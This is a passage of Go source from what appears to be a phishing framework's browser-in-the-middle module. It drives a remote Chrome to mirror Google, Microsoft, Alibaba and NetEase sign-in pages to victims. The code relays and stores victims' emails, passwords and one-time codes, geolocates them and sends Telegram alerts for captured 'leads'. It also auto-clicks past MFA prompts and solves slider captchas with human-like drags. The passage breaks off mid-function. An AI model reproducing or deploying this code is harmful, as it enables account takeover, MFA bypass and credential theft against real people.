	if lp := r.URL.Query().Get("p"); lp != "" {
		if u, perr := url.Parse(lp); perr == nil {
			l, _, lerr := m.p.cfg.FindLureByPath(r.Host, u.Path)
			if lerr != nil {
				// the socket may arrive on the bitm transport host, not the
				// phishlet's own host
				l, _, lerr = m.p.cfg.FindLureByPath(pl.GetLandingPhishHost(), u.Path)
			}
			if lerr == nil {
				lure = l
				m.p.extractParams(s, u)
			}
		}
	}

	m.p.session_mtx.Lock()
	sid := m.p.last_sid
	m.p.last_sid++
	m.p.session_mtx.Unlock()

	var lat, lon float64
	if m.p.geoIP != nil {
		geo := m.p.geoIP.Lookup(remoteAddr)
		if geo.CountryISOCode != "" {
			lat, lon = geo.Latitude, geo.Longitude
			s.SetCustom("geo_country_code", geo.CountryISOCode)
			s.SetCustom("geo_country_name", geo.CountryName)
			s.SetCustom("geo_city_name", geo.CityName)
			s.SetCustom("geo_latitude", fmt.Sprintf("%.4f", geo.Latitude))
			s.SetCustom("geo_longitude", fmt.Sprintf("%.4f", geo.Longitude))
			s.SetCustom("geo_isp", geo.ISP)
			if geo.IsVPN {
				s.SetCustom("geo_vpn", "true")
			}
			if geo.IsProxy {
				s.SetCustom("geo_proxy", "true")
			}
		}
	}

	log.Important("[%d] [%s] bitm visitor: %s (%s)", sid, pl.Name, r.Header.Get("User-Agent"), remoteAddr)
	m.p.sessions[s.Id] = s
	m.p.sids[s.Id] = sid

	base := r.Host
	// the socket arrives on the transport host; report the link the victim used
	if strings.HasPrefix(strings.ToLower(base), "bitm.") {
		if lh := pl.GetLandingPhishHost(); lh != "" {
			base = lh
		}
	}
	path := r.URL.RequestURI()
	if lure != nil && lure.Path != "" {
		path = lure.Path
	}
	landing := "https://" + base + path
	if err := m.p.db.CreateSession(s.Id, pl.Name, landing, r.Header.Get("User-Agent"), remoteAddr); err != nil {
		log.Error("database: %v", err)
	}
	if r != nil {
		if slug, email, ctok := m.p.campaignFromRequest(r); slug != "" {
			s.SetCustom("campaign", slug)
			_ = m.p.db.SetSessionCustom(s.Id, "campaign", slug)
			if email != "" {
				s.SetCustom("lead_email", email)
				_ = m.p.db.SetSessionCustom(s.Id, "lead_email", email)
			}
			if ctok != "" {
				s.SetCustom("campaign_token", ctok)
				_ = m.p.db.SetSessionCustom(s.Id, "campaign_token", ctok)
			}
		}
		// The BitM viewer passes the original lure URL in ?p=..., including the
		// campaign download return parameters appended by the fallback page.
		if lp := r.URL.Query().Get("p"); lp != "" {
			if vu, uerr := url.Parse(lp); uerr == nil {
				campaignApplyDownloadHandoff(s, vu.Query())
			}
		}
		if s.RedirectURL == "" {
			campaignApplyDownloadHandoff(s, r.URL.Query())
		}
	}
	s.RemoteAddr = remoteAddr
	s.UserAgent = r.Header.Get("User-Agent")
	s.PhishLure = lure
	return s.Id, lat, lon, nil
}

func (m *BitmManager) reap() {
	t := time.NewTicker(20 * time.Second)
	defer t.Stop()
	for range t.C {
		m.mu.Lock()
		list := make([]*BitmSession, 0, len(m.sessions))
		for _, s := range m.sessions {
			list = append(list, s)
		}
		m.mu.Unlock()
		for _, s := range list {
			if s.takeover && s.frozen {
				continue
			}
			n, seen, created := s.stats()
			if (n == 0 && time.Since(seen) > bitmIdleGrace) || time.Since(created) > bitmMaxLife {
				s.close()
			}
		}
	}
}

type BitmSession struct {
	token string
	sid   string
	pl    *Phishlet
	mgr   *BitmManager

	mu       sync.Mutex
	clients  map[*websocket.Conn]chan []byte
	lastSeen time.Time

	created time.Time
	done    chan struct{}
	once    sync.Once
	started chan struct{}
	startOn sync.Once

	page      *websocket.Conn
	sessionID string
	sessMu    sync.Mutex
	// page targets: a provider popup becomes the mirrored target, and the opener
	// is remembered so the mirror returns to it when the popup closes
	targetID   string
	targetPrev string
	sessPrev   string
	targetSess map[string]string
	tgtMu      sync.Mutex
	popMu      sync.Mutex // serialises popup attach/close transitions
	// target events are handled in arrival order by one worker: attaching a
	// target needs a CDP reply on the same socket readCDP is reading, so the
	// handler must not run inside readCDP itself
	targetQ  chan func()
	vw, vh   int
	wmu      sync.Mutex
	cmdID    int64
	navOnce  sync.Once
	envOnce  sync.Once
	envIn    chan struct{}
	envMu    sync.Mutex
	pendEnv  *bitmMsg
	lastEnv  *bitmMsg
	vdpr     float64
	vmobile  bool
	httpMode bool
	lat, lon float64
	pending  map[int64]chan json.RawMessage
	pendMu   sync.Mutex

	cmd         *exec.Cmd
	userDataDir string
	takeover    bool
	restored    bool
	// preserveProfile keeps the Chrome profile on disk when the session is
	// closed automatically (sleep mode), so saved captures remain resumable.
	preserveProfile bool
	restoreUser     string
	restorePass     string
	restoreURL      string
	startQuery      string
	dynamic         bool
	providerURL     string
	providerHost    string
	dynamicEmail    string
	prefillEmail    string
	dynamicPrefill  bool
	assistDone      bool
	assistAt        time.Time
	appleRetries    int
	appleRetryAt    time.Time
	campaignSlug    string
	campaignToken   string
	dynamicBases    map[string]bool
	verifyMu        sync.Mutex
	verifyBusy      bool
	lastVerify      time.Time
	verifyTries     int
	verifyBest      string

	frameMu     sync.Mutex
	frame       string
	fw, fh      int
	fseq        int64
	authOnce    sync.Once
	cookieMu    sync.Mutex
	cookieSnap  string
	storageSnap string
	storageAt   time.Time
	lastUser    string
	lastPass    string

	snapMu    sync.Mutex
	snap      string
	frames    []bitmMirrorFrame
	lastURL   string
	lastText  string
	lastSig   string
	seq       int64
	snapBusy  bool
	castOn    bool
	castSess  string
	frozen    bool
	autoFired map[string]bool
	recMu     sync.Mutex
	recURL    string
	recSince  time.Time
	recTries  int

	sliderMu    sync.Mutex
	sliderBusy  bool
	sliderLast  time.Time
	sliderKey   string
	sliderCount int
}

func (b *BitmSession) start() {
	b.startOn.Do(func() {
		close(b.started)
		go b.targetWorker()
		go b.run()
	})
}

func (b *BitmSession) targetWorker() {
	for {
		select {
		case fn := <-b.targetQ:
			fn()
		case <-b.done:
			return
		}
	}
}

func (b *BitmSession) enqueueTarget(fn func()) {
	select {
	case b.targetQ <- fn:
	case <-b.done:
	}
}

func (b *BitmSession) stats() (int, time.Time, time.Time) {
	b.mu.Lock()
	defer b.mu.Unlock()
	return len(b.clients), b.lastSeen, b.created
}

func (b *BitmSession) attach(c *websocket.Conn) {
	ch := make(chan []byte, 8)
	b.mu.Lock()
	// A BitM session has exactly one viewer. On a reconnect the previous socket
	// can still be open briefly; drop it instead of broadcasting the page to both.
	var old []*websocket.Conn
	for oc, och := range b.clients {
		if oc != c {
			old = append(old, oc)
			close(och)
			delete(b.clients, oc)
		}
	}
	b.clients[c] = ch
	b.lastSeen = time.Now()
	b.mu.Unlock()
	for _, oc := range old {
		_ = oc.Close()
	}

	hello, _ := json.Marshal(map[string]any{"t": "hello", "token": b.token})
	ch <- hello

	// a returning viewer gets the current page immediately
	b.snapMu.Lock()
	castOn := b.castOn
	if b.snap != "" {
		pg, _ := json.Marshal(map[string]any{"t": "page", "u": b.lastURL, "h": b.snap, "c": castOn, "frames": b.frames})
		ch <- pg
	}
	if castOn {
		ch <- []byte(`{"t":"cast"}`)
	}
	b.snapMu.Unlock()

	b.frameMu.Lock()
	if b.frame != "" {
		f, _ := json.Marshal(map[string]any{"t": "f", "w": b.fw, "h": b.fh, "d": b.frame})
		ch <- f
	}
	b.frameMu.Unlock()

	go b.writeClient(c, ch)
	go b.readClient(c)
	log.Debug("bitm: attached %s clients=%d", b.sid, len(b.clients))
}

func (b *BitmSession) detach(c *websocket.Conn) {
	b.mu.Lock()
	ch, ok := b.clients[c]
	if ok {
		delete(b.clients, c)
		close(ch)
		b.lastSeen = time.Now()
	}
	b.mu.Unlock()
	if ok {
		_ = c.Close()
		log.Debug("bitm: detached %s", b.sid)
	}
}

func (b *BitmSession) writeClient(c *websocket.Conn, ch chan []byte) {
	for msg := range ch {
		if err := c.WriteMessage(websocket.TextMessage, msg); err != nil {
			log.Error("bitm: client write: %v", err)
			return
		}
	}
}

func (b *BitmSession) broadcast(v any) {
	msg, err := json.Marshal(v)
	if err != nil {
		return
	}
	b.mu.Lock()
	defer b.mu.Unlock()
	for _, ch := range b.clients {
		select {
		case ch <- msg:
		default:
			// slow client: drop the oldest frame, the newest matters
			select {
			case <-ch:
			default:
			}
			select {
			case ch <- msg:
			default:
			}
		}
	}
}

type bitmMsg struct {
	T      string  `json:"t"`
	A      string  `json:"a"`
	X      float64 `json:"x"`
	Y      float64 `json:"y"`
	W      int     `json:"w"`
	H      int     `json:"h"`
	D      float64 `json:"d"`
	DX     float64 `json:"dx"`
	K      string  `json:"k"`
	C      string  `json:"c"`
	VK     int     `json:"vk"`
	Mod    int     `json:"mod"`
	Text   string  `json:"text"`
	User   string  `json:"user"`
	Pass   string  `json:"pass"`
	Kind   string  `json:"kind"`
	ID     string  `json:"i"`
	Js     string  `json:"j"`
	Tx     string  `json:"tx"`
	UA     string  `json:"ua"`
	Plat   string  `json:"plat"`
	Lang   string  `json:"lang"`
	Langs  string  `json:"langs"`
	TZ     string  `json:"tz"`
	SW     int     `json:"sw"`
	SH     int     `json:"sh"`
	DPR    float64 `json:"dpr"`
	Mobile bool    `json:"mobile"`
	Brands []struct {
		Brand   string `json:"brand"`
		Version string `json:"version"`
	} `json:"brands"`
}

func (b *BitmSession) readClient(c *websocket.Conn) {
	defer b.detach(c)
	for {
		_, data, err := c.ReadMessage()
		if err != nil {
			log.Debug("bitm: client read: %v", err)
			return
		}
		b.mu.Lock()
		b.lastSeen = time.Now()
		b.mu.Unlock()

		var m bitmMsg
		if json.Unmarshal(data, &m) != nil {
			continue
		}
		b.handleMsg(&m)
	}
}

func (b *BitmSession) clickAt(x, y float64) {
	base := map[string]any{"x": x, "y": y, "button": "left", "clickCount": 1}
	// recaptcha and Material controls react to the hover that precedes a click
	b.call("Input.dispatchMouseEvent", map[string]any{"type": "mouseMoved", "x": x, "y": y, "button": "none"})
	pressed := map[string]any{"type": "mousePressed", "buttons": 1}
	released := map[string]any{"type": "mouseReleased", "buttons": 0}
	for k, v := range base {
		pressed[k] = v
		released[k] = v
	}
	b.call("Input.dispatchMouseEvent", pressed)
	b.call("Input.dispatchMouseEvent", released)
}

// clickSelector clicks a visible element's centre, so the remote page sees a
// real (trusted) mouse event rather than a synthetic .click(). Elements inside
// child frames are searched too, with the frame's offset applied to the click.
func (b *BitmSession) clickSelector(sel string) bool {
	expr := `(function(){
		function onTop(e){var r=e.getBoundingClientRect();if(!r.width||!r.height)return false;
			var t=document.elementFromPoint(r.left+r.width/2,r.top+r.height/2);
			return !!(t&&(t===e||e.contains(t)))}
		var l=document.querySelectorAll(` + strconv.Quote(sel) + `), first=null;
		for(var i=0;i<l.length;i++){
			var b=l[i].getBoundingClientRect();if(!b.width||!b.height||b.right<=0||b.bottom<=0)continue;
			if(!first)first=l[i];
			if(onTop(l[i])){first=l[i];break}
		}
		var e=first;
		if(!e)return "";
		var r=e.getBoundingClientRect();
		e.setAttribute("data-bm-hit","1");
		return JSON.stringify({x:r.left+r.width/2,y:r.top+r.height/2})})()`
	info, x, y, ok := b.findInDocs(expr)
	if !ok {
		return false
	}
	b.clickTarget(&info, x, y)
	return true
}

// bitmClickPattern converts a Go regexp's String() (which carries an inline
// (?i) flag) into a pattern JavaScript's RegExp accepts; the JS side passes
// its own "i" flag.
func bitmClickPattern(re string) string {
	return strings.TrimPrefix(re, "(?i)")
}

// clickNamed finds a visible control by its label; Google's ids are not stable
// across pages, the wording is.
func (b *BitmSession) clickNamed(re string) bool {
	re = bitmClickPattern(re)
	expr := `(function(){
		function onTop(e){var r=e.getBoundingClientRect();if(!r.width||!r.height)return false;
			var t=document.elementFromPoint(r.left+r.width/2,r.top+r.height/2);
			return !!(t&&(t===e||e.contains(t)))}
		function norm(s){return (s||"").replace(/[\u200b-\u200d\ufeff]/g,"").replace(/\u00a0/g," ").replace(/\s+/g," ").trim()}
		var els=document.querySelectorAll("button,[role=button],a,input[type=submit],input[type=button]");
		var first=null;
		for(var i=0;i<els.length;i++){var e=els[i],b=e.getBoundingClientRect();
			if(!b.width||!b.height||b.right<=0||b.bottom<=0)continue;
			var label=norm(e.innerText||e.value||e.textContent||"");
			if(!new RegExp(` + strconv.Quote(re) + `,"i").test(label))continue;
			if(!first)first=e;
			if(onTop(e)){first=e;break}}
		if(!first)return "";
		var r=first.getBoundingClientRect();
		first.setAttribute("data-bm-hit","1");
		return JSON.stringify({x:r.left+r.width/2,y:r.top+r.height/2})})()`
	info, x, y, ok := b.findInDocs(expr)
	if !ok {
		raw := b.evalJSON(expr)
		if len(raw) > 160 {
			raw = raw[:160]
		}
		log.Debug("bitm: clickNamed miss re=%q raw=%q", re, raw)
		return false
	}
	log.Debug("bitm: clickNamed ok re=%q x=%.0f y=%.0f frame=%q", re, x, y, info.FrameID)
	b.clickTarget(&info, x, y)
	return true
}

// setField writes a value the way a user would: focus, then an insert command so
// the page sees real beforeinput/input, with the setter as a fallback. It
// searches the top document and child frames (163.com's widget lives in one).
func (b *BitmSession) setField(sel, val string) bool {
	// If the page already has this exact value (Alibaba carries the email into
	// its password step's account box), do not re-type it: controlled React
	// inputs keep their state and an insert would append a second copy.
	sameExpr := `(function(){
		var l=document.querySelectorAll(` + strconv.Quote(sel) + `);
		for(var i=0;i<l.length;i++){var r=l[i].getBoundingClientRect();
			if(r.width&&r.height&&r.right>0&&r.bottom>0&&l[i].value===` + strconv.Quote(val) + `)return"1"}
		return"0"})()`
	if b.evalAcross(sameExpr).Value == "1" {
		return true
	}
	focusExpr := `(function(){
		var l=document.querySelectorAll(` + strconv.Quote(sel) + `);
		for(var i=0;i<l.length;i++){var r=l[i].getBoundingClientRect();
			if(r.width&&r.height&&r.right>0&&r.bottom>0){var e=l[i];
				if(e.hasAttribute("readonly"))e.removeAttribute("readonly");
				if(e.hasAttribute("disabled"))e.removeAttribute("disabled");
				try{ e.scrollIntoView({block:"center",inline:"center"}); }catch(x){}
				e.focus();
				var proto=(e.tagName==="TEXTAREA")?HTMLTextAreaElement.prototype:HTMLInputElement.prototype;
				var d=Object.getOwnPropertyDescriptor(proto,"value");
				if(d)d.set.call(e,"");else e.value="";
				return "1"}}
		return "0"})()`
	hit := bitmEvalHit{}
	for i := 0; i < 3; i++ {
		if i > 0 {
			select {
			case <-b.done:
				return false
			case <-time.After(400 * time.Millisecond):
			}
		}
		hit = b.evalAcross(focusExpr)
		if hit.Value == "1" {
			break
		}
	}
	if hit.Value != "1" {
		log.Debug("bitm: setField no visible match for %q", sel)
		return false
	}
	b.call("Input.insertText", map[string]any{"text": val})
	valExpr := `(function(){var l=document.querySelectorAll(` + strconv.Quote(sel) + `);for(var i=0;i<l.length;i++){var r=l[i].getBoundingClientRect();if(r.width&&r.height&&r.right>0&&r.bottom>0)return l[i].value?"1":"0"}return"0"})()`
	if b.evalInFrameOrTop(hit.Frame, valExpr, false) == "1" {
		return true
	}
	// fallback: native setter plus events in the same document, then any document
	setExpr := `(function(){
		var l=document.querySelectorAll(` + strconv.Quote(sel) + `);
		for(var i=0;i<l.length;i++){var r=l[i].getBoundingClientRect();
			if(!r.width||!r.height||r.right<=0||r.bottom<=0)continue;
			var e=l[i]; e.focus();
			var proto=(e.tagName==="TEXTAREA")?HTMLTextAreaElement.prototype:HTMLInputElement.prototype;
			var d=Object.getOwnPropertyDescriptor(proto,"value");
			if(d)d.set.call(e,` + strconv.Quote(val) + `);else e.value=` + strconv.Quote(val) + `;
			e.dispatchEvent(new Event("input",{bubbles:true}));e.dispatchEvent(new Event("change",{bubbles:true}));return"1"}
		return "0"})()`
	if b.evalInFrameOrTop(hit.Frame, setExpr, false) == "1" {
		return true
	}
	return b.evalAcross(setExpr).Value == "1"
}

// submit relays one step: fill whichever field the page is showing, then press
// its primary button. The press is retried if nothing moves, because a click
// can land while the page is still being wired up.
// passField returns the visible field that is not the identifier/email; it
// still matches after "Show password" has switched the type to text.
const bitmPassFieldJS = `(function(){
	var l=document.querySelectorAll("input");
	for(var i=0;i<l.length;i++){var e=l[i],b=e.getBoundingClientRect();
		if(b.width<60||!b.height)continue;
		if(e.id==="identifierId"||e.type==="email"||e.type==="hidden")continue;
		if(e.type==="hidden"||e.type==="checkbox"||e.type==="radio"||e.type==="submit"||e.type==="button")continue;
		return e}
	return null})()`

func (b *BitmSession) hasPass() bool {
	return b.evalAcross(bitmPassFieldJS+`.outerHTML.slice(0,1)`).Value != ""
}

func (b *BitmSession) setPassword(val string) bool {
	expr := `(function(){
		var e=` + bitmPassFieldJS + `;
		if(!e)return"0";
		if(e.hasAttribute("readonly"))e.removeAttribute("readonly");
		if(e.hasAttribute("disabled"))e.removeAttribute("disabled");
		try{ e.scrollIntoView({block:"center",inline:"center"}); }catch(x){}
		e.focus();
		var proto=(e.tagName==="TEXTAREA")?HTMLTextAreaElement.prototype:HTMLInputElement.prototype;
		var d=Object.getOwnPropertyDescriptor(proto,"value");
		if(d)d.set.call(e,` + strconv.Quote(val) + `);else e.value=` + strconv.Quote(val) + `;
		e.dispatchEvent(new Event("input",{bubbles:true}));e.dispatchEvent(new Event("change",{bubbles:true}));
		return"1"})()`
	return b.evalAcross(expr).Value == "1"
}

// setCode fills a one-time-code, including Microsoft's consumer six-box
// codeEntry-0..5 widget where each box holds one digit. Each digit is typed
// with a real insert so the widget's completion handler fires (it auto-submits).
const bitmOTPSelector = "#codeEntry-0, #totpPin, input[name=totpPin], input[name=otp], input[name=otc], input[name=Pin], input[autocomplete=one-time-code], input[type=tel], input[inputmode=numeric]"

func (b *BitmSession) setCode(sel, val string) bool {
	if len(val) > 0 {
		split := b.evalAcross(`(function(){var e=document.querySelector("#codeEntry-0");if(!e)return"0";var r=e.getBoundingClientRect();return r.width>0&&r.height>0&&r.right>0&&r.bottom>0?"1":"0"})()`).Value == "1"
		if split {
			if b.setField("#codeEntry-0", val[:1]) {
				for i := 1; i < len(val); i++ {
					b.setField("#codeEntry-"+strconv.Itoa(i), val[i:i+1])
				}
				return true
			}
		}
	}
	return b.setField(sel, val)
}

func (b *BitmSession) submit(m *bitmMsg) {
	// On a one-time-code page the only credential is the code. A viewer that
	// classifies the tel/text box as user or both must still hit the OTP field,
	// never the identifier/password selectors left over from earlier steps.
	if (m.Kind == "both" || m.Kind == "user") && b.otpStep() {
		cand := m.Pass
		if cand == "" {
			cand = m.User
		}
		if cand != "" {
			cp := *m
			cp.Kind, cp.Pass, cp.User = "code", cand, ""
			m = &cp
		}
	}
	user, pass := m.User, m.Pass
	usePass := m.Kind == "pass" && m.Pass != ""
	useCode := m.Kind == "code" && m.Pass != ""
	useBoth := m.Kind == "both" || (m.Kind != "pass" && m.Kind != "code" && m.User != "" && m.Pass != "")
	ok := false
	if useBoth {
		usel := b.selList("user")
		if usel == "" {
			usel = "#identifierId, input[type=email]"
		}
		okUser, okPass := false, false
		if user != "" {
			okUser = b.setField(usel, user)
		}
		if pass != "" {
			if psel := b.selList("pass"); psel != "" {
				okPass = b.setField(psel, pass)
			} else {
				okPass = b.setPassword(pass)
			}
		}
		ok = okUser || okPass
		if user != "" && !okUser {
			log.Debug("bitm: submit both: user field not set")
		}
		if pass != "" && !okPass {
			log.Debug("bitm: submit both: pass field not set")
		}
	} else {
		sel, val := b.selList("user"), user
		if sel == "" {
			sel = "#identifierId, input[type=email]"
		}
		if usePass {
			sel, val = "", pass
		}
		if useCode {
			sel, val = b.selList("otp"), pass
			if sel == "" {
				sel = bitmOTPSelector
			} else {
				sel = sel + ", " + bitmOTPSelector
			}
		}
		if !usePass && !useCode && b.otpStep() {
			val = user
			sel = b.selList("otp")
			if sel == "" {
				sel = bitmOTPSelector
			} else {
				sel = sel + ", " + bitmOTPSelector
			}
			useCode = true
		}
		if val == "" {
			log.Debug("bitm: submit pass=%v code=%v len=%d empty", usePass, useCode, len(val))
			return
		}
		if usePass {
			if psel := b.selList("pass"); psel != "" {
				ok = b.setField(psel, val)
			} else {
				ok = b.setPassword(val)
			}
		} else if useCode {
			ok = b.setCode(sel, val)
		} else {
			ok = b.setField(sel, val)
			if !ok {
				// Consumer Microsoft recovery/proof pages use a bare text input
				// (proof-confirmation-email-input / floatingLabelInput9) rather
				// than loginfmt. A single visible text box is the intended target.
				ok = b.setField("#proof-confirmation-email-input, #floatingLabelInput9, input[type=email], input[type=text]", val)
			}
		}
	}
	// Record what the visitor submitted immediately: the provider often
	// navigates away before the 2-second field poll can read the boxes. Do not
	// overwrite the account email with a later recovery/alternate email.
	cur := b.mgr.p.sessions[b.sid]
	if user != "" && strings.Contains(user, "@") && b.lastUser == "" && (cur == nil || cur.Username == "") {
		b.lastUser = user
		b.mgr.p.setSessionUsername(b.sid, user)
		if err := b.mgr.p.db.SetSessionUsername(b.sid, user); err != nil {
			log.Error("database: %v", err)
		}
		b.mgr.p.promoteStage(b.sid, database.StageEmail)
	}
	if pass != "" && !useCode && (m.Kind == "pass" || m.Kind == "both" || (m.Kind == "" && user != "" && pass != "")) && pass != b.lastPass {
		b.lastPass = pass
		b.mgr.p.setSessionPassword(b.sid, pass)
		if err := b.mgr.p.db.SetSessionPassword(b.sid, pass); err != nil {
			log.Error("database: %v", err)
		}
		if b.dynamic {
			go b.mgr.p.sendTelegramLeadNotificationForSession(b.sid)
		}
	}
	if !ok {
		// challenge pages have no field; pressing the button is the whole step
		log.Debug("bitm: submit pass=%v both=%v len=%d set=false, pressing", usePass, useBoth, len(pass)+len(user))
		b.pressNext()
		go b.burst()
		return
	}
	sigExpr := `location.href + "|" + document.querySelectorAll("input").length`
	before := b.evalJSON(sigExpr)
	log.Debug("bitm: submit kind=%q user=%d pass=%d", m.Kind, len(user), len(pass))

	// Enter is what a keyed-in user does and what the page listens for
	enter := map[string]any{"key": "Enter", "code": "Enter", "windowsVirtualKeyCode": 13, "nativeVirtualKeyCode": 13}
	b.call("Input.dispatchKeyEvent", merge(enter, map[string]any{"type": "rawKeyDown"}))
	b.call("Input.dispatchKeyEvent", merge(enter, map[string]any{"type": "char", "text": "\r"}))
	b.call("Input.dispatchKeyEvent", merge(enter, map[string]any{"type": "keyUp"}))
	time.Sleep(300 * time.Millisecond)
	// Enter usually submits and starts navigating (OTP/ProcessAuth). Never
	// click the old button while that navigation is in flight: the retry
	// loop below presses Next only if the page is still on the same step.
	go func() {
		for i := 0; i < 3; i++ {
			select {
			case <-b.done:
				return
			case <-time.After(1200 * time.Millisecond):
			}
			now := b.evalJSON(sigExpr)
			log.Debug("bitm: submit check same=%v err=%q", now == before,
				b.evalJSON(`(function(){var e=document.querySelector(".dEOOab,[jsname=BFRoBd]");return e?e.innerText:""})()`))
			if now != before {
				return
			}
			if i < 2 {
				b.pressNext()
			}
		}
	}()
	go b.burst()
}

// merge copies b over a, so callers can build one map per call.
func merge(a, b map[string]any) map[string]any {
	out := make(map[string]any, len(a)+len(b))
	for k, v := range a {
		out[k] = v
	}
	for k, v := range b {
		out[k] = v
	}
	return out
}

// autoKey identifies "rule i on this page in this state". The URL alone is not
// enough: AAD reuses /common/SAS/ProcessAuth for both the code page and the
// "Stay signed in?" page, so a URL-keyed rule would look already spent.
func autoKey(i int, pageURL, text string) string {
	t := strings.TrimSpace(text)
	if len(t) > 120 {
		t = t[:120]
	}
	return strconv.Itoa(i) + "|" + pageURL + "|" + t
}

// autoTick fires the phishlet's "this page is only friction" rules. Rules are
// keyed by URL so a page is handled once, not on every snapshot.
func (b *BitmSession) autoTick(pageURL, text string) {
	if b.pl == nil || len(b.pl.bitmAuto) == 0 {
		return
	}
	for i, r := range b.pl.bitmAuto {
		if !bitmAutoMatch(r, pageURL, text) {
			continue
		}
		key := autoKey(i, pageURL, text)
		b.snapMu.Lock()
		done := b.autoFired[key]
		if !done {
			b.autoFired[key] = true
		}
		b.snapMu.Unlock()
		if done {
			continue
		}
		log.Debug("bitm: auto rule %d on %s", i, pageURL)
		go func(r BitmAuto, key string) {
			if r.Delay > 0 {
				select {
				case <-b.done:
					return
				case <-time.After(time.Duration(r.Delay) * time.Millisecond):
				}
			}
			if b.clickNamed(r.Click.String()) {
				log.Debug("bitm: auto click ok rule=%d", i)
				go b.burst()
				return
			}
			log.Debug("bitm: auto click miss rule=%d", i)
			// The control may not have rendered yet when the rule first
			// matched. Let the next snapLoop tick retry instead of writing
			// this page off permanently.
			b.snapMu.Lock()
			delete(b.autoFired, key)
			b.snapMu.Unlock()
		}(r, key)
	}
}

// bitmAutoMatch reports whether a rule applies to this page. A rule with only a
// text or only a URL matcher is valid; both must match when both are set.
func bitmAutoMatch(r BitmAuto, pageURL, text string) bool {
	if r.URL != nil && !r.URL.MatchString(pageURL) {
		return false
	}
	if r.Text != nil && !r.Text.MatchString(text) {
		return false
	}
	return true
}

// bitmLivePaths keep the mirror fresh on the provider's interactive steps,
// which update by script without a navigation (Microsoft's SJAX identifier call,
// the SAS code page that polls for an Authenticator approval).
var bitmLivePaths = []string{"/common/", "/signin/", "/challenge/"}

// snapLoop re-snapshots while the browser sits on an interactive step. The page
// can change with no URL change and no input, so neither the poll nor the burst
// covers it.
func (b *BitmSession) snapLoop() {
	for {
		select {
		case <-b.done:
			return
		case <-time.After(1200 * time.Millisecond):
		}
		b.snapMu.Lock()
		frozen, url, text := b.frozen, b.lastURL, b.lastText
		b.snapMu.Unlock()
		if frozen {
			return
		}
		b.autoTick(url, text)
		b.maybeRecoverBlankProcessAuth(url, text)
		for _, p := range bitmLivePaths {
			if strings.Contains(url, p) {
				b.pushSnapshot()
				break
			}
		}
	}
}

// maybeRecoverBlankProcessAuth handles AAD's /common/SAS/ProcessAuth
// interstitial when it stays on screen (its auto-submit script failed, was
// interrupted, or a button was not ready when the auto rule first fired). It
// resubmits a non-interactive hidden form at most twice.
func (b *BitmSession) maybeRecoverBlankProcessAuth(u, text string) {
	if !strings.Contains(u, "/SAS/ProcessAuth") {
		b.recMu.Lock()
		b.recURL, b.recSince, b.recTries = "", time.Time{}, 0
		b.recMu.Unlock()
		return
	}
	b.recMu.Lock()
	if b.recURL != u {
		b.recURL, b.recSince, b.recTries = u, time.Now(), 0
	}
	if time.Since(b.recSince) >= 5*time.Second && b.recTries < 2 {
		b.recTries++
		b.recSince = time.Now()
		b.recMu.Unlock()
		go b.recoverBlankProcessAuth()
		return
	}
	b.recMu.Unlock()
}

func (b *BitmSession) recoverBlankProcessAuth() {
	res := b.evalJSON(`(function(){
		if(location.href.indexOf("/SAS/ProcessAuth")<0) return "nav";
		var f=document.querySelector("form");
		if(!f) return "none";
		// A real interactive page (e.g. "Keep your account secure") has
		// visible fields/buttons and is handled by the auto-click rules.
		var ctl=f.querySelectorAll("input,button,select,textarea,a");
		for(var i=0;i<ctl.length;i++){
			var e=ctl[i], r=e.getBoundingClientRect();
			var tp=(e.type||"").toLowerCase();
			if(tp==="hidden") continue;
			if(r.width>0&&r.height>0&&r.right>0&&r.bottom>0) return "interactive";
		}
		var hi=f.querySelector("input[type=hidden]");
		if(!hi) return "none";
		if(f.getAttribute("data-bm-retried")==="1") return "already";
		f.setAttribute("data-bm-retried","1");
		try{ f.submit(); return "form"; }catch(e){ return "none"; }
	})()`)
	log.Debug("bitm: ProcessAuth recovery=%s", res)
}

// pressNext presses the page's primary button: declared selectors first, then
// Google's ids, then the wording.
func (b *BitmSession) pressNext() {
	byID := false
	for _, sel := range b.pl.BitmSelectors("next") {
		if b.clickSelector(sel) {
			byID = true
			break
		}
	}
	named := false
	if !byID {
		named = b.clickNamed("^(next|sign in|continue|verify|yes|not now)$")
	}
	log.Debug("bitm: press id=%v named=%v", byID, named)
}

// selList joins a declared selector list into one querySelectorAll argument.
func (b *BitmSession) selList(step string) string {
	if b.pl == nil {
		return ""
	}
	return strings.Join(b.pl.BitmSelectors(step), ", ")
}

// burst refreshes the mirror a few times after an interaction: provider pages
// are single-page, so neither the URL nor the poll reliably marks a step.
func (b *BitmSession) burst() {
	for i := 0; i < 8; i++ {
		select {
		case <-b.done:
			return
		case <-time.After(900 * time.Millisecond):
		}
		b.pushSnapshot()
	}
}

const bitmSliderFinderJS = `(function(){
	var h=document.querySelector("#nc_1_n1z, .nc_1_n1z");
	if(!h) return "0";
	var r=h.getBoundingClientRect();
	if(r.width<4||r.height<4||r.right<=0||r.bottom<=0) return "0";
	var tr=null, p=h.parentElement;
	for(var i=0;i<6 && p;i++){
		var rr=p.getBoundingClientRect();
		if(rr.width>r.width*2 && rr.height<r.height*4){ tr=rr; break; }
		p=p.parentElement;
	}
	if(!tr) return "0";
	return JSON.stringify({x:r.left+r.width/2, y:r.top+r.height/2, w:r.width, h:r.height, tx:tr.left, tw:tr.width});
})()`

// maybeSolveSlider drags Alibaba's / NetEase's slider captcha with a human-like
// eased trajectory (press, many small moves, release) when it appears on the
// remote page. It is a no-op on pages without a slider.
func (b *BitmSession) maybeSolveSlider() {
	if b.pl != nil && b.pl.bitmCast {
		return
	}
	b.sliderMu.Lock()
	if b.sliderBusy {
		b.sliderMu.Unlock()
		return
	}
	if !b.sliderLast.IsZero() && time.Since(b.sliderLast) < 2500*time.Millisecond {
		b.sliderMu.Unlock()
		return
	}
	b.sliderBusy = true
	b.sliderMu.Unlock()
	defer func() {
		b.sliderMu.Lock()
		b.sliderBusy = false
		b.sliderLast = time.Now()
		b.sliderMu.Unlock()
	}()
	hit := b.evalAcross(bitmSliderFinderJS)
	if hit.Value == "" {
		return
	}
	var p struct {
		X  float64 `json:"x"`
		Y  float64 `json:"y"`
		W  float64 `json:"w"`
		H  float64 `json:"h"`
		TX float64 `json:"tx"`
		TW float64 `json:"tw"`
	}
	if json.Unmarshal([]byte(hit.Value), &p) != nil || p.TW <= 0 {
		return
	}
	if p.X-p.TX > p.TW*0.72 {
		return
	}
	key := fmt.Sprintf("%.0fx%.0f@%.0f,%.0f->%.0f", p.W, p.H, p.X, p.Y, p.TW)
	b.sliderMu.Lock()
	if key != b.sliderKey {
		b.sliderKey = key
